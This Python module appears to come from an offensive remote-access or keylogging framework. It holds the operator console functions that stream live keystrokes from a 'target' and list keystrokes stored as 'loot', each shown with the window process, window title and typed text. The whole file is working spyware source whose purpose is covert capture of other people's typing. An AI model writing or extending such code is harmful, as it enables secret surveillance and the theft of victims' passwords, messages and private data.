import queue, time
from core.colors import Colors

def _fmt(e):
    ts = (e.get("ts") or "")[11:19]
    return f"[{ts}] {e.get('window_proc','?'):<18} | {e.get('window_title','?')[:40]:<40} | \"{str(e.get('keys',''))[:100]}\""

def stream(engine, listener, target):
    print(f"\n--- live keystrokes: {target} (Ctrl+C to stop) ---\n")
    try:
        while True:
            try: e = listener.queue.get(timeout=0.5)
            except queue.Empty:
                if getattr(listener, "_stop", None) and listener._stop.is_set(): break
                continue
            print(_fmt(e))
    except KeyboardInterrupt:
        raise

def show_saved(engine, target):
    if not engine.loot: return
    entries = engine.loot.get_keystrokes()
    if not entries: Colors.info("no keystrokes stored"); return
    print(f"\n--- saved keystrokes: {target} ({len(entries)}) ---")
    for e in entries: print(_fmt(e))
    print()
